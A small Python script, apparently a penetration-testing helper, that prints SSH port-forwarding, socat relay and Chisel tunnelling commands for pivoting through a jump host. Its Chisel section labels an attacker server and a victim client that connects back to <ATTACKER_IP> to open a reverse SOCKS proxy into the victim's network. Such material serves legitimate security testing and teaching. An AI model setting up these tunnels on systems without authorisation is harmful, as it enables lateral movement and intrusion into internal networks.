#!/usr/bin/env python3
import argparse

def main():
    parser = argparse.ArgumentParser(description="Pivoting & Tunneling Command Builder")
    parser.add_argument("--local-port", help="Local port to forward to", default="8080")
    parser.add_argument("--remote-ip", help="Remote Target IP (where the service is running)", default="127.0.0.1")
    parser.add_argument("--remote-port", help="Remote Target Port (the service port)", default="80")
    parser.add_argument("--ssh-server", help="SSH Jump Host (user@ip)", default="user@192.168.1.100")
    
    args = parser.parse_args()
    
    lp = args.local_port
    rip = args.remote_ip
    rp = args.remote_port
    ssh = args.ssh_server
    
    print(f"[*] Tunnel Builder")
    print(f"    Map Local {lp} --> {rip}:{rp} via {ssh}\n")
    
    print("--- SSH Local Port Forwarding (-L) ---")
    print("Access a service running on the target machine from your machine:")
    print(f"ssh -L {lp}:{rip}:{rp} {ssh}")
    
    print("\n--- SSH Dynamic Port Forwarding (-D) ---")
    print("Create a SOCKS proxy (configure ProxyChains to use port 1080):")
    print(f"ssh -D 1080 {ssh}")
    
    print("\n--- SSH Remote Port Forwarding (-R) ---")
    print("Expose your local listener to the remote network:")
    print(f"ssh -R {rp}:127.0.0.1:{lp} {ssh}")
    
    print("\n--- Chisel (SOCKS Proxy) ---")
    print("1. Server (Attacker): ./chisel server -p 8000 --reverse")
    print(f"2. Client (Victim):   ./chisel client <ATTACKER_IP>:8000 R:1080:socks")
    
    print("\n--- Socat (Port Relay) ---")
    print(f"socat TCP-LISTEN:{lp},fork TCP:{rip}:{rp}")

if __name__ == "__main__":
    main()
